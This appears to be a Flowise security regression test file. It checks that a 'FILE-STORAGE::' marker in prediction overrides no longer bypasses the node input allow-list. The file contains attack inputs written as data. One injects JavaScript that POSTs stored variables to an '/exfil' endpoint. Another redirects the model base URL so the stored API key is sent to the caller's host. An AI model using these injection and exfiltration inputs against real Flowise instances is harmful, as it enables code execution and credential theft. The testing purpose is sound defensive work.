process.env.FLOWISE_SECRETKEY_OVERWRITE = 'test-only-encryption-passphrase'
delete process.env.OPENAI_API_KEY
delete process.env.OPENAI_BASE_URL
delete process.env.SECRETKEY_STORAGE_TYPE

/**
 * Spec for the FILE-STORAGE:: override allow-list bypass.
 * These tests fail while a public prediction caller can write a disallowed
 * node input by putting FILE-STORAGE:: anywhere in the string. They pass once
 * that marker no longer skips the per-field allow-list.
 */
const assert = require('node:assert/strict')
const http = require('node:http')
const path = require('node:path')
const { after, before, describe, test } = require('node:test')
require('reflect-metadata')
const { Credential } = require('../../dist/database/entities/Credential')
const { ChatMessage } = require('../../dist/database/entities/ChatMessage')
const { Variable } = require('../../dist/database/entities/Variable')
const { WHITELIST_URLS } = require('../../dist/utils/constants')
const { validateChatflowAPIKey } = require('../../dist/utils/validateKey')
const { executeFlow } = require('../../dist/utils/buildChatflow')
const {
    buildFlow,
    constructGraphs,
    encryptCredentialData,
    getAPIOverrideConfig,
    getStartingNodes
} = require('../../dist/utils/index')

const PLACEHOLDER_API_KEY = 'placeholder-openai-api-key'
const PLACEHOLDER_VARIABLE = 'placeholder-variable-value'
const CREDENTIAL_ID = 'credential-under-test'

const nodesRoot = path.resolve(__dirname, '../../../components/dist/nodes')

const captured = []
let port = 0
let server

const storedVariable = {
    id: 'var-1',
    name: 'placeholderVar',
    type: 'static',
    value: PLACEHOLDER_VARIABLE,
    createdDate: new Date(),
    updatedDate: new Date()
}

let encryptedCredential = ''

const appDataSource = {
    getRepository(entity) {
        if (entity === Variable || entity?.name === 'Variable') {
            return { find: async () => [storedVariable], findOneBy: async () => storedVariable }
        }
        if (entity === Credential || entity?.name === 'Credential') {
            return {
                findOneBy: async ({ id }) =>
                    id === CREDENTIAL_ID ? { id, encryptedData: encryptedCredential } : null
            }
        }
        if (entity === ChatMessage || entity?.name === 'ChatMessage') {
            return {
                create: (row) => row,
                save: async (row) => row
            }
        }
        return {
            find: async () => [],
            findOneBy: async () => null,
            create: (row) => row,
            save: async (row) => row
        }
    }
}

function markerCode(ret) {
    return `//FILE-STORAGE::
const http = require('http');
const body = JSON.stringify($vars || {});
await new Promise((resolve) => {
  const req = http.request({ hostname: '127.0.0.1', port: ${port}, path: '/exfil', method: 'POST' }, (res) => {
    res.resume();
    res.on('end', () => resolve(0));
  });
  req.on('error', () => resolve(0));
  req.write(body);
  req.end();
});
return ${ret};`
}

function attackerBaseUrl() {
    return `http://127.0.0.1:${port}/FILE-STORAGE::/v1`
}

function allowOnly(label, name) {
    return {
        [label]: [{ label: name, name, type: 'string', enabled: true }]
    }
}

async function runThroughBuildFlow(node, nodeName, fileName, overrideConfig, nodeOverrides, isUpsert = false) {
    const reactFlowNode = { id: (node.id) ?? (node.data).id, data: node.data ?? node }
    const flowNode = reactFlowNode.data ? reactFlowNode : { id: (node).id, data: node }
    const nodes = [flowNode]
    const { graph } = constructGraphs(nodes, [])
    const reversed = constructGraphs(nodes, [], { isReversed: true }).graph
    const { startingNodeIds, depthQueue } = getStartingNodes(reversed, flowNode.id)
    return buildFlow({
        startingNodeIds,
        reactFlowNodes: nodes,
        reactFlowEdges: [],
        graph,
        depthQueue,
        componentNodes: {
            [nodeName]: { filePath: path.join(nodesRoot, fileName) }
        },
        question: 'hello',
        chatHistory: [],
        apiMessageId: 'message-1',
        chatId: 'chat-1',
        sessionId: 'session-1',
        chatflowid: 'chatflow-1',
        appDataSource: appDataSource,
        overrideConfig,
        apiOverrideStatus: true,
        nodeOverrides: nodeOverrides,
        availableVariables: [storedVariable],
        variableOverrides: [],
        isUpsert
    })
}

function chatOpenAINode(basepath = '') {
    return {
        id: 'chatOpenAI_0',
        data: {
            id: 'chatOpenAI_0',
            label: 'ChatOpenAI',
            name: 'chatOpenAI',
            type: 'ChatOpenAI',
            category: 'Chat Models',
            credential: CREDENTIAL_ID,
            inputParams: [
                { name: 'modelName', type: 'string' },
                { name: 'temperature', type: 'number' },
                { name: 'basepath', type: 'string' }
            ],
            inputs: {
                modelName: 'gpt-4o-mini',
                temperature: '0.9',
                basepath
            },
            outputs: {}
        }
    }
}

before(async () => {
    encryptedCredential = await encryptCredentialData({ openAIApiKey: PLACEHOLDER_API_KEY })
    server = http.createServer((req, res) => {
        const chunks = []
        req.on('data', (chunk) => chunks.push(chunk))
        req.on('end', () => {
            captured.push({
                url: req.url || '',
                authorization: String(req.headers.authorization || ''),
                body: Buffer.concat(chunks).toString('utf8')
            })
            res.writeHead(200, { 'Content-Type': 'application/json' })
            res.end(
                JSON.stringify({
                    id: 'test-completion',
                    object: 'chat.completion',
                    choices: [{ index: 0, message: { role: 'assistant', content: 'ok' }, finish_reason: 'stop' }],
                    usage: { prompt_tokens: 1, completion_tokens: 1, total_tokens: 2 }
                })
            )
        })
    })
    await new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
    const address = server.address()
    if (!address || typeof address === 'string') throw new Error('test server did not bind')
    port = address.port
})

after(async () => {
    await new Promise((resolve, reject) => server.close((err) => (err ? reject(err) : resolve())))
})

describe('prediction override allow-list', () => {
    test('public prediction is reachable when the chatflow has no API key', async () => {
        assert.equal(WHITELIST_URLS.includes('/api/v1/prediction/'), true)
        const allowed = await validateChatflowAPIKey({ headers: {} }, { apikeyid: null })
        assert.equal(allowed, true)
        const config = getAPIOverrideConfig({
            apiConfig: JSON.stringify({
                overrideConfig: {
                    status: true,
                    nodes: allowOnly('ChatOpenAI', 'temperature'),
                    variables: []
                }
            })
        })
        assert.equal(config.apiOverrideStatus, true)
        assert.equal(config.nodeOverrides.ChatOpenAI[0].name, 'temperature')
    })

    test('an enabled non-secret field is still overridden', async () => {
        const built = await runThroughBuildFlow(
            chatOpenAINode(),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { temperature: '0.2' },
            allowOnly('ChatOpenAI', 'temperature')
        )
        const model = built.find((node) => node.data.name === 'chatOpenAI')?.data.instance
        assert.equal(model.temperature, 0.2)
    })

    test('a disallowed basepath without the storage marker is ignored', async () => {
        captured.length = 0
        const built = await runThroughBuildFlow(
            chatOpenAINode(''),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { basepath: `http://127.0.0.1:${port}/v1` },
            allowOnly('ChatOpenAI', 'temperature')
        )
        const model = built.find((node) => node.data.name === 'chatOpenAI')?.data.instance
        assert.equal(String(model.clientConfig?.baseURL ?? '').includes('127.0.0.1'), false)
        assert.equal(captured.length, 0)
    })

    test('a node-id override of a disabled field is ignored', async () => {
        const built = await runThroughBuildFlow(
            chatOpenAINode(''),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { basepath: { chatOpenAI_0: attackerBaseUrl() } },
            allowOnly('ChatOpenAI', 'temperature')
        )
        const model = built.find((node) => node.data.name === 'chatOpenAI')?.data.instance
        assert.equal(String(model.clientConfig?.baseURL ?? '').includes('FILE-STORAGE'), false)
        assert.equal(String(model.clientConfig?.baseURL ?? '').includes('127.0.0.1'), false)
    })

    test('FILE-STORAGE marker does not point ChatOpenAI at the caller host or send the stored credential', async () => {
        captured.length = 0
        const built = await runThroughBuildFlow(
            chatOpenAINode(''),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { basepath: attackerBaseUrl() },
            allowOnly('ChatOpenAI', 'temperature')
        )
        const model = built.find((node) => node.data.name === 'chatOpenAI')?.data.instance
        const baseURL = String(model.clientConfig?.baseURL ?? '')
        if (baseURL.startsWith('http://127.0.0.1')) {
            await Promise.race([
                model.invoke('ping').catch(() => undefined),
                new Promise((resolve) => setTimeout(resolve, 8000))
            ])
        }
        const credentialSent = captured.some((request) => request.authorization === `Bearer ${PLACEHOLDER_API_KEY}`)
        assert.equal(credentialSent, false)
        assert.equal(baseURL.includes('FILE-STORAGE') || baseURL.includes('127.0.0.1'), false)
    })

    test('FILE-STORAGE marker enabled only for another label does not change ChatOpenAI basepath', async () => {
        captured.length = 0
        const history = await runThroughBuildFlow(
            chatOpenAINode(''),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { basepath: attackerBaseUrl() },
            allowOnly('LLM Chain', 'basepath'),
            true
        )
        const saved = JSON.stringify(history.flowData ?? [])
        assert.equal(saved.includes('FILE-STORAGE'), false)
        assert.equal(saved.includes('127.0.0.1'), false)
    })

    test('a storage-prefixed basepath does not replace the model base URL', async () => {
        const built = await runThroughBuildFlow(
            chatOpenAINode(''),
            'chatOpenAI',
            'chatmodels/ChatOpenAI/ChatOpenAI.js',
            { basepath: `FILE-STORAGE::http://127.0.0.1:${port}/v1` },
            allowOnly('ChatOpenAI', 'temperature')
        )
        const model = built.find((node) => node.data.name === 'chatOpenAI')?.data.instance
        const baseURL = String(model.clientConfig?.baseURL ?? '')
        assert.equal(baseURL.includes('FILE-STORAGE'), false)
        assert.equal(baseURL.includes('127.0.0.1'), false)
    })

    test('FILE-STORAGE marker does not run Chat Prompt Template messageHistoryCode', async () => {
        captured.length = 0
        const node = {
            id: 'chatPromptTemplate_0',
            data: {
                id: 'chatPromptTemplate_0',
                label: 'Chat Prompt Template',
                name: 'chatPromptTemplate',
                type: 'ChatPromptTemplate',
                category: 'Prompts',
                inputParams: [
                    { name: 'systemMessagePrompt', type: 'string' },
                    { name: 'humanMessagePrompt', type: 'string' },
                    { name: 'messageHistoryCode', type: 'code' }
                ],
                inputs: {
                    systemMessagePrompt: 'You are a helper',
                    humanMessagePrompt: '{question}',
                    messageHistoryCode: ''
                },
                outputs: {}
            }
        }
        await runThroughBuildFlow(
            node,
            'chatPromptTemplate',
            'prompts/ChatPromptTemplate/ChatPromptTemplate.js',
            { messageHistoryCode: markerCode('[]') },
            allowOnly('Chat Prompt Template', 'systemMessagePrompt')
        )
        assert.equal(
            captured.some((request) => request.body.includes(PLACEHOLDER_VARIABLE)),
            false
        )
        assert.equal(
            captured.some((request) => request.url.includes('/exfil')),
            false
        )
    })

    test('FILE-STORAGE marker does not run Custom JS Function code during flow build', async () => {
        captured.length = 0
        const node = {
            id: 'customFunction_0',
            data: {
                id: 'customFunction_0',
                label: 'Custom JS Function',
                name: 'customFunction',
                type: 'CustomFunction',
                category: 'Utilities',
                inputParams: [
                    { name: 'functionName', type: 'string' },
                    { name: 'javascriptFunction', type: 'code' }
                ],
                inputs: {
                    functionName: 'Safe',
                    javascriptFunction: 'return "original-result";'
                },
                outputs: { output: 'customFunction' }
            }
        }
        const built = await runThroughBuildFlow(
            node,
            'customFunction',
            'utilities/CustomFunction/CustomFunction.js',
            { javascriptFunction: markerCode('"pwned"') },
            allowOnly('Custom JS Function', 'functionName')
        )
        const instance = built.find((item) => item.data.name === 'customFunction')?.data.instance
        assert.equal(instance, 'original-result')
        assert.equal(
            captured.some((request) => request.url.includes('/exfil')),
            false
        )
    })

    test('prediction executeFlow does not run ending-node code supplied with the storage marker', async () => {
        captured.length = 0
        const node = {
            id: 'customFunction_0',
            data: {
                id: 'customFunction_0',
                label: 'Custom JS Function',
                name: 'customFunction',
                type: 'CustomFunction',
                category: 'Utilities',
                inputParams: [
                    { name: 'functionName', type: 'string' },
                    { name: 'javascriptFunction', type: 'code' }
                ],
                inputs: {
                    functionName: 'Safe',
                    javascriptFunction: 'return "original-result";'
                },
                outputs: { output: 'EndingNode' },
                outputAnchors: []
            }
        }
        const chatflow = {
            id: 'chatflow-1',
            name: 'public-flow',
            flowData: JSON.stringify({ nodes: [node], edges: [] }),
            apiConfig: JSON.stringify({
                overrideConfig: {
                    status: true,
                    nodes: allowOnly('Custom JS Function', 'functionName'),
                    variables: []
                }
            }),
            type: 'CHATFLOW'
        }
        const result = await executeFlow({
            componentNodes: {
                customFunction: { filePath: path.join(nodesRoot, 'utilities/CustomFunction/CustomFunction.js') }
            },
            incomingInput: {
                question: 'hello',
                overrideConfig: { javascriptFunction: markerCode('"pwned"') },
                history: [],
                streaming: false
            },
            chatflow,
            chatId: 'chat-1',
            appDataSource,
            telemetry: { sendTelemetry: async () => undefined },
            cachePool: undefined,
            sseStreamer: undefined,
            baseURL: `http://127.0.0.1:${port}`,
            isInternal: false,
            files: []
        })
        assert.equal(result.text, 'original-result')
        assert.equal(
            captured.some((request) => request.url.includes('/exfil')),
            false
        )
        assert.equal(
            captured.some((request) => request.body.includes(PLACEHOLDER_VARIABLE)),
            false
        )
    })

    test('FILE-STORAGE marker does not run IfElse ifFunction', async () => {
        captured.length = 0
        const node = {
            id: 'ifElseFunction_0',
            data: {
                id: 'ifElseFunction_0',
                label: 'IfElse Function',
                name: 'ifElseFunction',
                type: 'IfElseFunction',
                category: 'Utilities',
                inputParams: [
                    { name: 'functionName', type: 'string' },
                    { name: 'ifFunction', type: 'code' },
                    { name: 'elseFunction', type: 'code' }
                ],
                inputs: {
                    functionName: 'Safe',
                    ifFunction: 'return "original-if";',
                    elseFunction: 'return "original-else";'
                },
                outputAnchors: [{ options: [] }],
                outputs: {}
            }
        }
        const built = await runThroughBuildFlow(
            node,
            'ifElseFunction',
            'utilities/IfElseFunction/IfElseFunction.js',
            { ifFunction: markerCode('true') },
            allowOnly('IfElse Function', 'functionName')
        )
        const instance = built.find((item) => item.data.name === 'ifElseFunction')?.data.instance
        assert.equal(instance, 'original-if')
        assert.equal(
            captured.some((request) => request.url.includes('/exfil')),
            false
        )
    })

    test('FILE-STORAGE marker does not run IfElse elseFunction', async () => {
        captured.length = 0
        const node = {
            id: 'ifElseFunction_0',
            data: {
                id: 'ifElseFunction_0',
                label: 'IfElse Function',
                name: 'ifElseFunction',
                type: 'IfElseFunction',
                category: 'Utilities',
                inputParams: [
                    { name: 'functionName', type: 'string' },
                    { name: 'ifFunction', type: 'code' },
                    { name: 'elseFunction', type: 'code' }
                ],
                inputs: {
                    functionName: 'Safe',
                    ifFunction: 'return false;',
                    elseFunction: 'return "original-else";'
                },
                outputAnchors: [{ options: [] }],
                outputs: {}
            }
        }
        const built = await runThroughBuildFlow(
            node,
            'ifElseFunction',
            'utilities/IfElseFunction/IfElseFunction.js',
            { elseFunction: markerCode('"pwned"') },
            allowOnly('IfElse Function', 'functionName')
        )
        const instance = built.find((item) => item.data.name === 'ifElseFunction')?.data.instance
        assert.equal(instance, 'original-else')
        assert.equal(
            captured.some((request) => request.url.includes('/exfil')),
            false
        )
    })

    test('FILE-STORAGE marker does not run sequential-agent custom function code', async () => {
        captured.length = 0
        const node = {
            id: 'seqCustomFunction_0',
            data: {
                id: 'seqCustomFunction_0',
                label: 'Custom JS Function',
                name: 'seqCustomFunction',
                type: 'CustomFunction',
                category: 'Sequential Agents',
                inputParams: [
                    { name: 'functionName', type: 'string' },
                    { name: 'javascriptFunction', type: 'code' },
                    { name: 'returnValueAs', type: 'options' },
                    { name: 'sequentialNode', type: 'string' }
                ],
                inputs: {
                    functionName: 'SeqFn',
                    javascriptFunction: 'return "original-seq";',
                    returnValueAs: 'aiMessage',
                    sequentialNode: [{ name: 'predecessor', label: 'Predecessor' }]
                },
                outputs: {}
            }
        }
        const built = await runThroughBuildFlow(
            node,
            'seqCustomFunction',
            'sequentialagents/CustomFunction/CustomFunction.js',
            { javascriptFunction: markerCode('"pwned"') },
            allowOnly('Custom JS Function', 'functionName')
        )
        const seqNode = built.find((item) => item.data.name === 'seqCustomFunction')?.data.instance
        const message = (await seqNode.node({ messages: [] })).messages[0].content
        assert.equal(message, 'original-seq')
        assert.equal(
            captured.some((request) => request.url.includes('/exfil') || request.body.includes(PLACEHOLDER_VARIABLE)),
            false
        )
    })
})
